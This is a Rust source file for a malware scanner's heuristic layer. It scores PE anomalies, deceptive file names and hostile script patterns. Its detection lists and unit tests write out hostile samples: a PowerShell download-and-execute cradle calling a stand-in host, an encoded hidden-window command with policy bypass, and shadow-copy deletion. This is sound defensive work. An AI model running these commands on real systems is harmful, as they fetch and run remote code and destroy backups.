//! Generic heuristic rules (detection layer 3).
//!
//! Each rule adds weighted *indicators*; a file is reported as `Suspicious`
//! only when the summed score reaches [`REPORT_THRESHOLD`], with the score as
//! confidence (capped at 89 so a heuristic alone is never "conclusive" and
//! never auto-quarantines — see `Verdict::is_conclusive`). This keeps false
//! positives on legitimate packed installers in the "ask the user" bucket.
//!
//! Covered:
//! * file-name deception (double extension, right-to-left override),
//! * executables disguised with document extensions,
//! * PE anomalies (packer sections, high-entropy code, W+X sections, entry
//!   point outside sections),
//! * script obfuscation / download-and-execute patterns.

use ss_core::verdict::{DetectionLayer, ThreatLevel, Verdict};

/// Minimum score for a heuristic verdict.
pub const REPORT_THRESHOLD: u32 = 60;
/// Heuristic confidence ceiling (keeps heuristics non-conclusive).
pub const MAX_CONFIDENCE: u32 = 89;

/// One matched indicator.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Indicator {
    /// Stable id, e.g. `PE.HighEntropyCode`.
    pub id: &'static str,
    /// Weight added to the score.
    pub weight: u32,
}

/// Result of running all heuristics on one object.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct HeuristicReport {
    /// Matched indicators, in rule order.
    pub indicators: Vec<Indicator>,
}

impl HeuristicReport {
    fn add(&mut self, id: &'static str, weight: u32) {
        self.indicators.push(Indicator { id, weight });
    }

    /// Total score.
    pub fn score(&self) -> u32 {
        self.indicators.iter().map(|i| i.weight).sum()
    }

    /// Verdict if the score reaches the threshold. The detection name is the
    /// heaviest indicator, prefixed with `Heur.`.
    pub fn verdict(&self) -> Option<Verdict> {
        let score = self.score();
        if score < REPORT_THRESHOLD {
            return None;
        }
        let top = self.indicators.iter().max_by_key(|i| i.weight)?;
        let conf = u8::try_from(score.min(MAX_CONFIDENCE)).unwrap_or(89);
        Some(Verdict::new(
            ThreatLevel::Suspicious,
            DetectionLayer::Heuristic,
            Some(&format!("Heur.{}", top.id)),
            conf,
        ))
    }
}

const DOC_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif",
    "mp3", "mp4", "avi", "zip", "csv",
];
const EXEC_EXTS: &[&str] = &[
    "exe", "scr", "com", "pif", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "hta", "ps1",
    "msi", "lnk", "cpl",
];
const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "hta", "bat", "cmd", "sh",
];

fn ext_of(name: &str) -> Option<String> {
    let base = name.rsplit(['/', '\\', '>']).next().unwrap_or(name);
    base.rsplit_once('.').map(|(_, e)| e.to_ascii_lowercase())
}

/// Run every heuristic against `data` whose display name is `name`.
pub fn analyze(name: &str, data: &[u8]) -> HeuristicReport {
    let mut r = HeuristicReport::default();
    filename_rules(name, &mut r);
    let is_pe = data.len() >= 2 && &data[..2] == b"MZ";
    if is_pe {
        if ext_of(name).is_some_and(|e| DOC_EXTS.contains(&e.as_str())) {
            r.add("DisguisedExecutable", 75);
        }
        if let Some(pe) = Pe::parse(data) {
            pe_rules(&pe, data, &mut r);
        }
    } else if ext_of(name).is_some_and(|e| SCRIPT_EXTS.contains(&e.as_str()))
        || looks_like_script(data)
    {
        script_rules(data, &mut r);
    }
    r
}

fn filename_rules(name: &str, r: &mut HeuristicReport) {
    let base = name.rsplit(['/', '\\', '>']).next().unwrap_or(name);
    if base.contains('\u{202E}') {
        r.add("RtloFilename", 80);
    }
    let parts: Vec<String> = base.split('.').map(str::to_ascii_lowercase).collect();
    if parts.len() >= 3 {
        let last = &parts[parts.len() - 1];
        let prev = &parts[parts.len() - 2];
        if EXEC_EXTS.contains(&last.as_str()) && DOC_EXTS.contains(&prev.as_str()) {
            r.add("DoubleExtension", 65);
        }
    }
}

// ---------------------------------------------------------------------------
// Minimal, bounds-checked PE parser (no allocation beyond the section list).
// ---------------------------------------------------------------------------

#[derive(Debug)]
struct Section {
    name: [u8; 8],
    virtual_address: u32,
    virtual_size: u32,
    raw_ptr: u32,
    raw_size: u32,
    characteristics: u32,
}

#[derive(Debug)]
struct Pe {
    entry_point: u32,
    sections: Vec<Section>,
    import_dir_size: u32,
}

const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;
const IMAGE_SCN_CNT_CODE: u32 = 0x0000_0020;

fn u16_at(d: &[u8], o: usize) -> Option<u16> {
    d.get(o..o + 2).map(|b| u16::from_le_bytes([b[0], b[1]]))
}
fn u32_at(d: &[u8], o: usize) -> Option<u32> {
    d.get(o..o + 4)
        .map(|b| u32::from_le_bytes([b[0], b[1], b[2], b[3]]))
}

impl Pe {
    fn parse(d: &[u8]) -> Option<Self> {
        let lfanew = u32_at(d, 0x3C)? as usize;
        if d.get(lfanew..lfanew + 4)? != b"PE\0\0" {
            return None;
        }
        let coff = lfanew + 4;
        let nsec = usize::from(u16_at(d, coff + 2)?);
        let opt_size = usize::from(u16_at(d, coff + 16)?);
        let opt = coff + 20;
        let magic = u16_at(d, opt)?;
        let entry_point = u32_at(d, opt + 16)?;
        // Data directory 1 (imports): PE32 at opt+104, PE32+ at opt+120.
        let dd = match magic {
            0x10B => opt + 96,
            0x20B => opt + 112,
            _ => return None,
        };
        let import_dir_size = u32_at(d, dd + 8 + 4).unwrap_or(0);
        let sec_table = opt + opt_size;
        if nsec > 96 {
            return None; // PE spec limit
        }
        let mut sections = Vec::with_capacity(nsec);
        for i in 0..nsec {
            let s = sec_table + i * 40;
            let mut name = [0u8; 8];
            name.copy_from_slice(d.get(s..s + 8)?);
            sections.push(Section {
                name,
                virtual_size: u32_at(d, s + 8)?,
                virtual_address: u32_at(d, s + 12)?,
                raw_size: u32_at(d, s + 16)?,
                raw_ptr: u32_at(d, s + 20)?,
                characteristics: u32_at(d, s + 36)?,
            });
        }
        Some(Self {
            entry_point,
            sections,
            import_dir_size,
        })
    }
}

/// Shannon entropy in bits per byte.
pub fn entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[usize::from(b)] += 1;
    }
    #[allow(clippy::cast_precision_loss)]
    let n = data.len() as f64;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            #[allow(clippy::cast_precision_loss)]
            let p = c as f64 / n;
            -p * p.log2()
        })
        .sum()
}

const PACKER_SECTIONS: &[&[u8]] = &[
    b"UPX0",
    b"UPX1",
    b"UPX2",
    b".aspack",
    b".adata",
    b".MPRESS1",
    b".MPRESS2",
    b".petite",
    b".nsp0",
    b".nsp1",
    b".themida",
    b".vmp0",
    b".vmp1",
    b"PEC2",
    b".packed",
];

fn pe_rules(pe: &Pe, d: &[u8], r: &mut HeuristicReport) {
    let trimmed = |n: &[u8; 8]| -> Vec<u8> { n.iter().copied().take_while(|&b| b != 0).collect() };
    if pe
        .sections
        .iter()
        .any(|s| PACKER_SECTIONS.contains(&trimmed(&s.name).as_slice()))
    {
        r.add("PE.PackerSection", 25);
    }
    let mut high_entropy_code = false;
    for s in &pe.sections {
        let exec = s.characteristics & (IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_CNT_CODE) != 0;
        if exec && s.characteristics & IMAGE_SCN_MEM_WRITE != 0 {
            r.add("PE.WritableCode", 25);
        }
        let start = s.raw_ptr as usize;
        let end = start.saturating_add(s.raw_size as usize).min(d.len());
        if exec && start < end && end - start >= 1024 && entropy(&d[start..end]) > 7.2 {
            high_entropy_code = true;
        }
    }
    if high_entropy_code {
        r.add("PE.HighEntropyCode", 30);
    }
    let ep_in_section = pe.sections.iter().any(|s| {
        let size = s.virtual_size.max(s.raw_size);
        pe.entry_point >= s.virtual_address
            && pe.entry_point < s.virtual_address.saturating_add(size)
    });
    if pe.entry_point != 0 && !ep_in_section {
        r.add("PE.EntryOutsideSections", 30);
    }
    if let Some(last) = pe.sections.last() {
        if pe.sections.len() > 1
            && last.characteristics & IMAGE_SCN_MEM_EXECUTE != 0
            && pe.entry_point >= last.virtual_address
        {
            r.add("PE.EntryInLastSection", 15);
        }
    }
    if pe.import_dir_size == 0 {
        r.add("PE.NoImports", 15);
    }
}

// ---------------------------------------------------------------------------
// Scripts
// ---------------------------------------------------------------------------

fn looks_like_script(d: &[u8]) -> bool {
    let head = &d[..d.len().min(256)];
    head.starts_with(b"#!") || contains_ci(head, b"<script") || contains_ci(head, b"powershell")
}

fn contains_ci(hay: &[u8], needle: &[u8]) -> bool {
    hay.windows(needle.len())
        .any(|w| w.eq_ignore_ascii_case(needle))
}

/// Longest run of base64 alphabet characters.
fn longest_base64_run(d: &[u8]) -> usize {
    let mut best = 0;
    let mut cur = 0;
    for &b in d {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

fn script_rules(d: &[u8], r: &mut HeuristicReport) {
    let d = &d[..d.len().min(4 * 1024 * 1024)];
    let enc =
        contains_ci(d, b"-encodedcommand") || contains_ci(d, b" -enc ") || contains_ci(d, b" -e ");
    if enc && longest_base64_run(d) >= 200 {
        r.add("Script.EncodedCommand", 45);
    }
    let decode = contains_ci(d, b"frombase64string")
        || contains_ci(d, b"atob(")
        || contains_ci(d, b"base64 -d");
    let exec = contains_ci(d, b"invoke-expression")
        || contains_ci(d, b"iex(")
        || contains_ci(d, b"iex ")
        || contains_ci(d, b"eval(")
        || contains_ci(d, b"| sh")
        || contains_ci(d, b"|sh");
    if decode && exec {
        r.add("Script.DecodeAndExecute", 40);
    }
    let download = contains_ci(d, b"downloadstring")
        || contains_ci(d, b"downloadfile")
        || contains_ci(d, b"invoke-webrequest")
        || contains_ci(d, b"urldownloadtofile")
        || contains_ci(d, b"msxml2.xmlhttp")
        || contains_ci(d, b"curl ")
        || contains_ci(d, b"wget ");
    if download && exec {
        r.add("Script.DownloadAndExecute", 45);
    }
    if contains_ci(d, b"-windowstyle hidden") || contains_ci(d, b"-w hidden") {
        r.add("Script.HiddenWindow", 15);
    }
    if contains_ci(d, b"executionpolicy bypass")
        || contains_ci(d, b"-ep bypass")
        || contains_ci(d, b"-exec bypass")
    {
        r.add("Script.PolicyBypass", 15);
    }
    if contains_ci(d, b"vssadmin delete shadows")
        || contains_ci(d, b"wbadmin delete catalog")
        || contains_ci(d, b"bcdedit /set {default} recoveryenabled no")
    {
        r.add("Script.ShadowCopyDeletion", 60);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Build a tiny PE32 with the given sections: (name, characteristics, raw bytes).
    pub(crate) fn make_pe(
        sections: &[(&[u8], u32, Vec<u8>)],
        entry: u32,
        imports: bool,
    ) -> Vec<u8> {
        let mut d = vec![0u8; 0x400];
        d[0] = b'M';
        d[1] = b'Z';
        d[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        d[0x80..0x84].copy_from_slice(b"PE\0\0");
        let coff = 0x84;
        d[coff..coff + 2].copy_from_slice(&0x14Cu16.to_le_bytes());
        d[coff + 2..coff + 4]
            .copy_from_slice(&u16::try_from(sections.len()).unwrap().to_le_bytes());
        d[coff + 16..coff + 18].copy_from_slice(&224u16.to_le_bytes());
        let opt = coff + 20;
        d[opt..opt + 2].copy_from_slice(&0x10Bu16.to_le_bytes());
        d[opt + 16..opt + 20].copy_from_slice(&entry.to_le_bytes());
        if imports {
            d[opt + 96 + 12..opt + 96 + 16].copy_from_slice(&40u32.to_le_bytes());
        }
        let table = opt + 224;
        let mut raw_ptr = 0x400u32;
        let mut va = 0x1000u32;
        let mut bodies = Vec::new();
        for (i, (name, ch, body)) in sections.iter().enumerate() {
            let s = table + i * 40;
            d[s..s + name.len()].copy_from_slice(name);
            let len = u32::try_from(body.len()).unwrap();
            d[s + 8..s + 12].copy_from_slice(&len.to_le_bytes());
            d[s + 12..s + 16].copy_from_slice(&va.to_le_bytes());
            d[s + 16..s + 20].copy_from_slice(&len.to_le_bytes());
            d[s + 20..s + 24].copy_from_slice(&raw_ptr.to_le_bytes());
            d[s + 36..s + 40].copy_from_slice(&ch.to_le_bytes());
            raw_ptr += len;
            va += len.next_multiple_of(0x1000).max(0x1000);
            bodies.extend_from_slice(body);
        }
        d.extend_from_slice(&bodies);
        d
    }

    fn pseudo_random(n: usize) -> Vec<u8> {
        let mut x: u64 = 0x9E37_79B9_7F4A_7C15;
        (0..n)
            .map(|_| {
                x ^= x << 13;
                x ^= x >> 7;
                x ^= x << 17;
                x.to_le_bytes()[0]
            })
            .collect()
    }

    const CODE: u32 = IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_EXECUTE | 0x4000_0000;

    #[test]
    fn plain_pe_is_not_flagged() {
        let pe = make_pe(
            &[
                (b".text", CODE, vec![0x90; 4096]),
                (b".rdata", 0x4000_0040, vec![1; 512]),
            ],
            0x1000,
            true,
        );
        let r = analyze("tool.exe", &pe);
        assert!(r.verdict().is_none(), "{r:?}");
    }

    #[test]
    fn packed_pe_is_suspicious_but_not_conclusive() {
        let pe = make_pe(
            &[
                (b"UPX0", CODE | IMAGE_SCN_MEM_WRITE, vec![0; 512]),
                (b"UPX1", CODE | IMAGE_SCN_MEM_WRITE, pseudo_random(8192)),
            ],
            0x9000_0000,
            false,
        );
        let r = analyze("setup.exe", &pe);
        let v = r.verdict().expect("should flag");
        assert_eq!(v.level, ThreatLevel::Suspicious);
        assert!(v.confidence <= 89 && !v.is_conclusive());
        let ids: Vec<_> = r.indicators.iter().map(|i| i.id).collect();
        assert!(
            ids.contains(&"PE.PackerSection") && ids.contains(&"PE.HighEntropyCode"),
            "{ids:?}"
        );
    }

    #[test]
    fn disguised_executable_and_double_extension() {
        let pe = make_pe(&[(b".text", CODE, vec![0x90; 2048])], 0x1000, true);
        let r = analyze("Downloads/invoice_8841.pdf.exe", &pe);
        assert!(r.indicators.iter().any(|i| i.id == "DoubleExtension"));
        assert!(r.verdict().is_some());
        let r = analyze("photo.jpg", &pe);
        assert_eq!(
            r.verdict().unwrap().name.as_deref(),
            Some("Heur.DisguisedExecutable")
        );
    }

    #[test]
    fn rtlo_filename() {
        assert!(analyze("cv\u{202E}fdp.exe", b"x").verdict().is_some());
    }

    #[test]
    fn malicious_powershell_patterns() {
        let s = format!(
            "powershell -WindowStyle Hidden -ep bypass -enc {}",
            "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
                .repeat(4)
        );
        assert!(analyze("run.ps1", s.as_bytes()).verdict().is_some());
        let dl = b"$c = New-Object Net.WebClient; IEX($c.DownloadString('http://x/a'))";
        assert!(analyze("a.ps1", dl).score() >= 45);
        let ransom = b"vssadmin delete shadows /all /quiet";
        assert!(analyze("x.bat", ransom).verdict().is_some());
    }

    #[test]
    fn benign_script_is_clean() {
        let s = b"#!/bin/sh\nset -e\ncargo build --release\necho done\n";
        assert!(analyze("build.sh", s).verdict().is_none());
    }

    #[test]
    fn truncated_or_garbage_pe_does_not_panic() {
        for n in 0..300 {
            let mut d = vec![0xFFu8; n];
            if n >= 2 {
                d[0] = b'M';
                d[1] = b'Z';
            }
            let _ = analyze("x.exe", &d);
        }
        let mut d = make_pe(&[(b".text", CODE, vec![0; 64])], 0x1000, true);
        d[0x3C..0x40].copy_from_slice(&u32::MAX.to_le_bytes());
        let _ = analyze("x.exe", &d);
    }

    #[test]
    fn entropy_bounds() {
        assert!(entropy(&[0; 1000]) < 0.01);
        assert!(entropy(&pseudo_random(65536)) > 7.9);
    }
}
